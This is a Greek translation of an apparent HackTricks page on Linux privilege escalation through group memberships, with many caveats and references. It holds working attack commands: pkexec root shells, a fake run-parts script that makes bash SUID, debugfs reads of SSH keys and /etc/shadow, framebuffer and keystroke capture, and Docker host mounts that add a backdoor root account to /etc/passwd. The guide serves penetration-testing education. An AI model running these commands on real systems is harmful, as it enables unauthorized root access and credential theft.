# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Ενδιαφέρουσες ομάδες - Linux Privesc

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Ομάδες Sudo/Admin

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Μέθοδος 1**

**Μερικές φορές**, η πολιτική **/etc/sudoers** ενός συστήματος (ή ένα αρχείο που περιλαμβάνεται σε αυτήν) περιέχει καταχωρίσεις όπως:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Αυτό σημαίνει ότι κάθε χρήστης που αντιστοιχεί σε οποιαδήποτε από τις δύο καταχωρίσεις μπορεί να εκτελέσει οποιαδήποτε εντολή ως οποιοσδήποτε χρήστης-στόχος μέσω του `sudo` (με την επιφύλαξη της υπόλοιπης πολιτικής).<sup>[[3]](#references)</sup>

Αν ισχύει αυτό, για να **γίνετε root, αρκεί να εκτελέσετε**:

```
sudo su
```

Αν το `sudo -l` επιτρέπει μια περιορισμένη εκτέλεση του `adduser` με μόνο ένα όνομα χρήστη, ελέγξτε αν δημιουργεί μια κύρια ομάδα με το ίδιο όνομα, η οποία δεν υπάρχει ήδη. Ένας νέος λογαριασμός σε αυτήν την ομάδα μπορεί να αποκτήσει προνόμια αν η ισχύουσα πολιτική sudoers τα παραχωρεί ήδη στο `%group`· επαληθεύστε τόσο τη συμπεριφορά δημιουργίας ομάδας όσο και τον κανόνα ομάδας προτού θεωρήσετε ότι πρόκειται για οδό κλιμάκωσης προνομίων. Η δημιουργία λογαριασμού τροποποιεί το σύστημα, γι' αυτό ελέγξτε πρώτα την πολιτική.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Μέθοδος 2

Βρείτε όλα τα δυαδικά αρχεία suid και ελέγξτε αν υπάρχει το δυαδικό αρχείο **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Αν το **pkexec είναι δυαδικό αρχείο SUID**, μπορεί να εκτελέσει ένα πρόγραμμα ως άλλος χρήστης μόνο όταν το polkit εξουσιοδοτεί την αιτούμενη ενέργεια· το bit SUID από μόνο του δεν εγγυάται πρόσβαση root. Ελέγξτε την εγκατεστημένη πολιτική και την εξουσιοδότηση της συνεδρίας-στόχου, αντί να υποθέτετε ότι αρκεί η συμμετοχή στις ομάδες **sudo** ή **admin** .<sup>[[4]](#references)[[5]](#references)</sup>

Για τη χωριστή οδό [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), επαληθεύστε πρώτα ότι το `pkexec` είναι εκτελέσιμο αρχείο **που ανήκει στον root και έχει SUID** . Ένα εγκατεστημένο δυαδικό αρχείο χωρίς αυτό το bit δεν αποτελεί την τοπική κλιμάκωση προνομίων SUID που περιγράφεται στη γνωμάτευση. Μια συμβολοσειρά έκδοσης upstream αποτελεί απλώς ένδειξη: οι διανομές μπορούν να [μεταφέρουν τη διόρθωση σε παλαιότερες εκδόσεις πακέτων](https://ubuntu.com/security/CVE-2021-4034), επομένως ελέγξτε το εγκατεστημένο πακέτο του προμηθευτή και τα μέτρα μετριασμού πριν το χαρακτηρίσετε ευάλωτο.

Το [CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) αφορά διαφορετική οδό του polkit: μια συνθήκη ανταγωνισμού στην εξουσιοδότηση D-Bus και όχι ένα ελάττωμα SUID του `pkexec`. Εξετάστε το εγκατεστημένο πακέτο polkit του προμηθευτή και αν μια προσβάσιμη προνομιούχα ενέργεια D-Bus μπορεί να επιφέρει χρήσιμη αλλαγή· μια οδός δημιουργίας λογαριασμού απαιτεί επίσης κατάλληλη υπηρεσία, όπως το AccountsService, ενώ η πρόσβαση sudo οποιασδήποτε νέας ομάδας εξαρτάται από την ισχύουσα πολιτική sudo. Μια αναφερόμενη έκδοση polkit ή μια εγκατεστημένη υπηρεσία από μόνη της αποτελεί απλώς υποψήφια ένδειξη, ιδίως όταν οι προμηθευτές [μεταφέρουν διορθώσεις σε παλαιότερες εκδόσεις](https://access.redhat.com/security/cve/cve-2021-3560). Η παθητική απαρίθμηση δεν πρέπει να ενεργοποιεί τη συνθήκη ανταγωνισμού.

Σε διανομές που εξακολουθούν να χρησιμοποιούν το παλαιότερο backend Local Authority, ελέγξτε τους κανόνες ομάδων του με:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Τα σχετικά ονόματα ομάδων και οι προεπιλογές διαφέρουν ανά διανομή· μια ομάδα είναι χρήσιμη εδώ μόνο αν αναφέρεται στην τοπική πολιτική.<sup>[[5]](#references)</sup>

Για να **γίνετε root, μπορείτε να εκτελέσετε**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Αν προσπαθήσετε να εκτελέσετε το **pkexec** και εμφανιστεί αυτό το **σφάλμα**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

Σε μια συνεδρία SSH χωρίς καταχωρισμένο πράκτορα ελέγχου ταυτότητας, το `pkexec` μπορεί να αποτύχει με αυτό το σφάλμα ακόμη κι όταν η πολιτική θα επέτρεπε διαφορετικά την ενέργεια· το polkit τεκμηριώνει το `pkttyagent` ως πράκτορα ελέγχου ταυτότητας κειμένου για συνεδρίες εκτός περιβάλλοντος επιφάνειας εργασίας. Η ακριβής συμπεριφορά εξαρτάται από την έκδοση και τη διανομή, οπότε επαληθεύστε την τοπική πολιτική και τη ρύθμιση του agent. Μια λύση που έχει αναφερθεί για επηρεαζόμενες εκδόσεις του NixOS χρησιμοποιεί **2 διαφορετικές συνεδρίες SSH**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Ένας ACL που αρνείται σε έναν λογαριασμό πρόσβαση στο `su` διέπει αυτό το εκτελέσιμο, όχι κάθε διαδρομή προς μια ενέργεια που επιτρέπεται από διαχειριστή. Αν διαρρεύσουν ανεξάρτητα διαπιστευτήρια διαχειριστή, ελέγξτε αν η ισχύουσα πολιτική polkit επιτρέπει μια ξεχωριστή ενέργεια, όπως την εκκίνηση μιας προσωρινής υπηρεσίας συστήματος μέσω του `systemd-run`, ποια ταυτότητα δέχεται ο agent ελέγχου ταυτότητας και ποια ταυτότητα θα χρησιμοποιήσει η υπηρεσία που θα προκύψει. [Το Polkit διακρίνει τον έλεγχο ταυτότητας ως κάτοχος της συνεδρίας από τον έλεγχο ταυτότητας ως διαχειριστής](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), ενώ το [systemd-run μπορεί να ζητήσει μια προσωρινή υπηρεσία από τον διαχειριστή συστήματος](https://systemd.io/CONTROL_GROUP_INTERFACE/). Μια καταχώριση ιστορικού, μια εγκατεστημένη εντολή ή ένα αναγνώσιμο αρχείο πολιτικής από μόνα τους δεν αποδεικνύουν ότι υπάρχει εξουσιοδότηση ή ότι τα διαπιστευτήρια είναι έγκυρα· η παθητική εξέταση δεν πρέπει να υποβάλλει διαπιστευτήρια ούτε να εκκινεί μια μονάδα.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Ομάδα wheel

Μερικές φορές, μια πολιτική sudoers μπορεί επίσης να περιέχει αυτήν την καταχώριση:

```
%wheel	ALL=(ALL:ALL) ALL
```

Αυτό σημαίνει ότι κάθε χρήστης που αντιστοιχεί στην καταχώριση μπορεί να εκτελέσει οποιαδήποτε εντολή ως οποιοσδήποτε χρήστης-στόχος μέσω του `sudo` (με την επιφύλαξη της υπόλοιπης πολιτικής).<sup>[[3]](#references)</sup>

Αν ισχύει αυτό, για να **γίνετε root, μπορείτε απλώς να εκτελέσετε**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Ομάδα shadow

Σε συστήματα όπου τα δικαιώματα το επιτρέπουν, οι χρήστες της ομάδας **shadow** μπορούν να **διαβάσουν** το **/etc/shadow**· επαληθεύστε τα πραγματικά δικαιώματα και τις ACL στον στόχο:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Επομένως, διαβάστε το αρχείο και προσπαθήστε να **σπάσετε ορισμένα hash**.

Μια σύντομη διευκρίνιση σχετικά με την κατάσταση κλειδώματος κατά την εξέταση hash:
- Οι καταχωρίσεις με `!` ή `*` γενικά δεν επιτρέπουν διαδραστική σύνδεση με κωδικό πρόσβασης.
- Το `!hash` σημαίνει ότι ο κωδικός πρόσβασης έχει κλειδωθεί· οι υπόλοιποι χαρακτήρες είναι το πεδίο κωδικού πρόσβασης όπως ήταν πριν από το κλείδωμα.
- Ένα πεδίο που περιέχει `*` δεν είναι έγκυρο hash `crypt(3)` και εμποδίζει τη σύνδεση UNIX με κωδικό πρόσβασης· μην συμπεραίνετε από αυτό αν είχε οριστεί προηγουμένως κωδικός πρόσβασης.
Αυτό είναι χρήσιμο για την ταξινόμηση λογαριασμών, ακόμη και όταν η άμεση σύνδεση δεν είναι δυνατή.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Ομάδα staff

**staff**: Επιτρέπει στους χρήστες να προσθέτουν τοπικές τροποποιήσεις στο σύστημα (`/usr/local`) χωρίς να χρειάζονται δικαιώματα root (σημειώστε ότι τα εκτελέσιμα στο `/usr/local/bin` βρίσκονται στη μεταβλητή PATH κάθε χρήστη και ενδέχεται να «υπερισχύουν» των εκτελέσιμων με το ίδιο όνομα στα `/bin` και `/usr/bin`). Συγκρίνετε με την ομάδα «adm», η οποία σχετίζεται περισσότερο με την παρακολούθηση και την ασφάλεια.<sup>[[2]](#references)[[7]](#references)</sup>

Σε διαμορφώσεις Debian όπου το `/usr/local/bin` προηγείται του `/usr/bin` στο `PATH` (όπως στα παρακάτω παραδείγματα), μια εντολή χωρίς πλήρη διαδρομή επιλύεται πρώτα στην έκδοση του `/usr/local/bin`· επιβεβαιώστε το ενεργό `PATH` στον στόχο.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Αν μια διεργασία με αυξημένα δικαιώματα επιλύει μια εντολή χωρίς πλήρη διαδρομή μέσω ενός εγγράψιμου `/usr/local/bin`, η αντικατάσταση αυτής της εντολής μπορεί να οδηγήσει σε εκτέλεση με τα δικαιώματα της διεργασίας· επιβεβαιώστε την πραγματική διαδρομή και το έναυσμα πριν από τη δοκιμή.

Σε συστήματα Ubuntu, το `pam_motd` εκτελεί εκτελέσιμα σκριπτ μέσω του `run-parts --lsbsysinit` ως root κατά τη σύνδεση· οι εργασίες cron μπορεί επίσης να χρησιμοποιούν το `run-parts`, αλλά αυτό εξαρτάται από τη διανομή και τη διαμόρφωση.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Σε μια νέα σύνδεση SSH, το `pspy` μπορεί να βοηθήσει να επιβεβαιώσετε αν αυτή η διαδρομή εκτελείται πράγματι στον στόχο· μπορεί να παρακολουθεί τις γραμμές εντολών των διεργασιών χωρίς δικαιώματα root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Εκμετάλλευση**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Ομάδα Disk

Η συμμετοχή στην ομάδα **disk** μπορεί να παρέχει απευθείας πρόσβαση σε συσκευές μπλοκ και συχνά **ισοδυναμεί σχεδόν με πρόσβαση root**· το Debian την περιγράφει ως σε μεγάλο βαθμό ισοδύναμη με root, αλλά επαληθεύστε τα πραγματικά δικαιώματα των συσκευών και τη διάταξη αποθήκευσης στον στόχο.<sup>[[7]](#references)</sup>

Οι συνήθεις διαδρομές συσκευών περιλαμβάνουν την `/dev/sd*`, αλλά οι NVMe και άλλες διατάξεις αποθήκευσης χρησιμοποιούν διαφορετικά ονόματα.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

Το `debugfs` λειτουργεί σε συστήματα αρχείων ext2/ext3/ext4· διαδρομές όπως οι `/root` και `/etc/shadow` παραπάνω είναι αρχεία μέσα στο ανοιγμένο σύστημα αρχείων, ενώ το δεύτερο όρισμα της `dump` είναι μια διαδρομή εξόδου στο εγγενές σύστημα αρχείων.<sup>[[8]](#references)</sup> Για παράδειγμα, αυτό εξάγει το `/tmp/asd1.txt` από το ανοιγμένο σύστημα αρχείων στο `/tmp/asd2.txt` στο εγγενές σύστημα αρχείων:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Η επιλογή `-w` ανοίγει το σύστημα αρχείων με δικαιώματα ανάγνωσης και εγγραφής, ενώ η εντολή `write` αντιγράφει ένα εγγενές αρχείο στο ανοιγμένο σύστημα αρχείων. Αποφύγετε τη χρήση της σε προσαρτημένο ενεργό σύστημα αρχείων, επειδή οι απευθείας τροποποιήσεις μπορούν να προκαλέσουν αλλοίωση του συστήματος αρχείων· όταν είναι δυνατό, εργαστείτε με εικόνα εκτός σύνδεσης.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Ομάδα Video

Με την εντολή `w` μπορείτε να δείτε **ποιοι χρήστες είναι συνδεδεμένοι στο σύστημα** και θα εμφανιστεί μια έξοδος όπως η ακόλουθη.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Η καταχώριση **tty1** προσδιορίζει την πρώτη εικονική κονσόλα Linux· από μόνη της δεν αποδεικνύει ότι κάποιος χρήστης βρίσκεται φυσικά μπροστά στο μηχάνημα, ιδίως σε κοντέινερ ή άλλα περιβάλλοντα.<sup>[[21]](#references)</sup>

Σε συστήματα που διαθέτουν αναγνώσιμη συσκευή framebuffer, η συμμετοχή στην ομάδα **video** μπορεί να παρέχει πρόσβαση σε αυτήν τη συσκευή. Η διεπαφή framebuffer του Linux τεκμηριώνει ότι η `/dev/fb0` είναι μια αναγνώσιμη συσκευή μνήμης που μπορεί να αντιγραφεί για τη λήψη στιγμιότυπου οθόνης· η διαδρομή `/sys/class/graphics/fb0/virtual_size` είναι διαθέσιμη μόνο όταν υπάρχει αυτό το χαρακτηριστικό fbdev στο sysfs, οπότε ελέγξτε πρώτα τον στόχο.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Αν η εγκατεστημένη έκδοση του **GIMP** διαθέτει εισαγωγέα ακατέργαστων δεδομένων, ανοίξτε το **`screen.raw`** με αυτόν· η υποστήριξη και τα στοιχεία ελέγχου διαφέρουν ανάλογα με την έκδοση και το πρόσθετο.<sup>[[22]](#references)</sup>

![Ομάδα Disk - Ομάδα Video: Για να ανοίξετε την ακατέργαστη εικόνα, μπορείτε να χρησιμοποιήσετε το GIMP· επιλέξτε το αρχείο screen.raw και ως τύπο αρχείου επιλέξτε Raw image data](<../../../images/image (463).png>)

Ορίστε το πλάτος και το ύψος της εικόνας ώστε να αντιστοιχούν στις διαστάσεις του framebuffer· δοκιμάστε τις διαθέσιμες μορφές εικονοστοιχείων/τύπους εικόνας μέχρι το αποτέλεσμα να είναι ευανάγνωστο.<sup>[[9]](#references)</sup>

![Ομάδα Disk - Ομάδα Video: Έπειτα τροποποιήστε το πλάτος και το ύψος ώστε να αντιστοιχούν σε αυτά της οθόνης και δοκιμάστε διαφορετικούς τύπους εικόνας (επιλέξτε αυτόν που εμφανίζει καλύτερα την οθόνη)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Ομάδα Input

Σε συστήματα όπου η ομάδα `input` έχει δικαιώματα ανάγνωσης στις συσκευές συμβάντων πληκτρολογίου, ένα μέλος μπορεί να παρακολουθεί τις ακατέργαστες πληκτρολογήσεις από αυτήν τη συσκευή. Ελέγξτε πρώτα την πραγματική λειτουργία και τις ACL: μια ενεργή τοπική συνεδρία μπορεί να αποκτά πρόσβαση μέσω ACL `uaccess`, ενώ το όνομα της ομάδας από μόνο του δεν εγγυάται πρόσβαση.<sup>[[23]](#references)[[24]](#references)</sup>

Εντοπίστε τον χειριστή `eventX` του πληκτρολογίου, επιβεβαιώστε ότι ο τρέχων λογαριασμός μπορεί να διαβάσει τον κόμβο του και, στη συνέχεια, παρακολουθήστε μια σύντομη εξουσιοδοτημένη δοκιμή με το `evtest`. **Μην** χρησιμοποιήσετε το `--grab`: αποκτά αποκλειστική πρόσβαση και μπορεί να εμποδίσει άλλες εφαρμογές να λαμβάνουν είσοδο.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

Το `EV_KEY` αναφέρει κωδικούς πλήκτρων και όχι ολοκληρωμένο κείμενο: η τιμή `1` δηλώνει πάτημα, η `0` απελευθέρωση και η `2` επανάληψη. Έτσι μπορεί να αποκαλυφθούν πλήκτρα που πληκτρολογούνται σε άλλη συνεδρία με το ίδιο φυσικό πληκτρολόγιο, συμπεριλαμβανομένων διαπιστευτηρίων, αλλά αυτό από μόνο του δεν παρέχει πρόσβαση root. Ένας compositor επιφάνειας εργασίας δεν αναιρεί την πρόσβαση στον ακατέργαστο κόμβο συσκευής.<sup>[[25]](#references)</sup>

Για τους ευρύτερους ελέγχους ταυτότητας και συνεδρίας, δείτε [χρήστες και συνεδρίες](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Ομάδα root

Η συμμετοχή στην ομάδα **root** δεν σας δίνει το UID του root, αλλά τα αρχεία με δικαίωμα εγγραφής από την ομάδα, που ανήκουν στον `root`, μπορεί να είναι αξιοσημείωτα όταν τα χρησιμοποιούν προνομιούχες υπηρεσίες ή βιβλιοθήκες. Επαληθεύστε τα πραγματικά δικαιώματα του αρχείου και τον τρόπο χρήσης του πριν το θεωρήσετε διαδρομή κλιμάκωσης προνομίων.

**Ελέγξτε ποια αρχεία μπορούν να τροποποιήσουν τα μέλη της ομάδας root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Ομάδα Docker

Η συμμετοχή στην ομάδα `docker` παρέχει πρόσβαση επιπέδου root στον δαίμονα Docker σε τυπικές εγκαταστάσεις rootful. Επειδή οι προσαρτήσεις bind είναι από προεπιλογή αναγνώσιμες και εγγράψιμες, ένας χρήστης που μπορεί να ελέγχει αυτόν τον δαίμονα μπορεί να προσαρτήσει το `/` του κεντρικού συστήματος σε ένα κοντέινερ και να τροποποιήσει αρχεία του κεντρικού συστήματος· αυτό ουσιαστικά παρέχει δικαιώματα root στο κεντρικό σύστημα.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Η συμμετοχή σε ομάδες ενδέχεται να μην είναι συγχρονισμένη μεταξύ των `/etc/group`, `/etc/gshadow` και του διακριτικού της τρέχουσας διεργασίας. Αν ένας χρήστης δεν εμφανίζεται στο `id -nG`, αλλά η εντολή `newgrp docker` πετυχαίνει, ελέγξτε την ομάδα που εμφανίζει η εντολή `id` στο νέο κέλυφος και δοκιμάστε αν η υποδοχή Docker είναι πράγματι εγγράψιμη και εξυπηρετεί έναν δαίμονα rootful. Το όνομα της ομάδας από μόνο του δεν αποδεικνύει έλεγχο του κεντρικού συστήματος. Περιορίστε οποιονδήποτε αυτοματοποιημένο έλεγχο `newgrp`, ώστε να μην καθυστερήσει η απαρίθμηση από μια προτροπή κωδικού πρόσβασης.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Τέλος, αν δεν σας αρέσει καμία από τις προηγούμενες προτάσεις ή δεν λειτουργούν για κάποιον λόγο (τείχος προστασίας του API του Docker;), μπορείτε πάντα να δοκιμάσετε να **εκτελέσετε ένα προνομιούχο κοντέινερ και να διαφύγετε από αυτό** , όπως εξηγείται εδώ:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Αν έχετε δικαιώματα εγγραφής στην υποδοχή Docker, διαβάστε [**αυτήν την ανάρτηση σχετικά με την κλιμάκωση προνομίων μέσω κατάχρησης της υποδοχής Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Ομάδα lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Ομάδα Adm

Συνήθως, τα **μέλη** της ομάδας **`adm`** έχουν δικαιώματα **ανάγνωσης αρχείων καταγραφής** που βρίσκονται μέσα στο _/var/log/_.\
Επομένως, αν έχετε παραβιάσει έναν χρήστη αυτής της ομάδας, θα πρέπει οπωσδήποτε να **ελέγξετε τα αρχεία καταγραφής**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Ομάδες backup / operator / lp / mail

Αυτές οι ομάδες έχουν σημασίες που εξαρτώνται από την υπηρεσία και τη διανομή. Το Debian τεκμηριώνει την ομάδα `backup` για ανάθεση εργασιών δημιουργίας και επαναφοράς αντιγράφων ασφαλείας, την `lp` για δαίμονες εκτυπωτών και την `mail` για το `/var/mail`, επομένως ελέγξτε τα τοπικά δικαιώματα πριν θεωρήσετε τη συμμετοχή σε αυτές διαδρομή απόκτησης προνομίων.<sup>[[7]](#references)</sup>

Συχνά αποτελούν διαδρομές **ανακάλυψης διαπιστευτηρίων** και όχι άμεσης απόκτησης δικαιωμάτων root:
- **backup**: μπορεί να εκθέσει αρχεία αντιγράφων ασφαλείας με ρυθμίσεις, κλειδιά, αποτυπώματα βάσεων δεδομένων ή διακριτικά πρόσβασης.
- **operator**: λειτουργική πρόσβαση ειδική για κάθε πλατφόρμα, η οποία μπορεί να διαρρεύσει ευαίσθητα δεδομένα κατά τον χρόνο εκτέλεσης.
- **lp**: οι ουρές και οι κατάλογοι εκτύπωσης μπορούν να περιέχουν το περιεχόμενο εγγράφων.
- **mail**: οι ουρές αλληλογραφίας μπορούν να εκθέσουν συνδέσμους επαναφοράς, κωδικούς OTP και εσωτερικά διαπιστευτήρια.

Αντιμετωπίστε την ιδιότητα μέλους σε αυτή την ομάδα ως εύρημα έκθεσης δεδομένων υψηλής αξίας και διερευνήστε την επαναχρησιμοποίηση κωδικών πρόσβασης/διακριτικών.

## <span class="translation-source-anchor" id="auth-group"></span>Ομάδα auth

Στο OpenBSD, όταν έχει ρυθμιστεί το S/Key, το `/etc/skey` ανήκει στο `root:auth` και η πρόσβαση στις εγγραφές του απαιτεί συμμετοχή στην ομάδα `auth`· Οι εγγραφές YubiKey αποθηκεύονται στο `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Μια ευάλωτη ρύθμιση του OpenBSD 6.6 με ενεργοποιημένο το S/Key ή το YubiKey επέτρεπε σε τοπικούς χρήστες με δικαιώματα `auth` να αποκτήσουν δικαιώματα root· Η Qualys τεκμηριώνει την προϋπόθεση και την αλυσίδα εκμετάλλευσης, και το συνδεδεμένο PoC την υλοποιεί.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Έλεγχος ταυτότητας pkexec/pkttyagent χωρίς συνεδρία GUI (NixOS issue #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups — Wiki του Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Σελίδες εγχειριδίου του Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Εγχειρίδιο αναφοράς του polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Εγχειρίδιο αναφοράς του polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Εγχειρίδιο ασφάλειας του Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Σελίδα εγχειριδίου Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Η συσκευή προσωρινής μνήμης καρέ — Τεκμηρίωση του πυρήνα Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Σελίδες εγχειριδίου του Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Σελίδες εγχειριδίου του Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — Παρακολούθηση διεργασιών Linux χωρίς προνόμια](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Διαχείριση του Docker ως μη-root χρήστης](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Εκτέλεση κοντέινερ — Τεκμηρίωση Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — Σελίδες εγχειριδίου του OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — Σελίδες εγχειριδίου του OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Ευπάθειες ελέγχου ταυτότητας στο OpenBSD — Συμβουλευτική ανακοίνωση ασφαλείας της Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC τοπικής εκμετάλλευσης](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Κατανεμημένες από το Linux συσκευές (έκδοση 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Εισαγωγή και εξαγωγή εικόνων — Τεκμηρίωση GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Οδηγίες για τα δικαιώματα της συσκευής beep — Πηγές Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — εγχειρίδιο systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Κωδικοί συμβάντων εισόδου — τεκμηρίωση πυρήνα Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Σελίδες εγχειριδίου Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
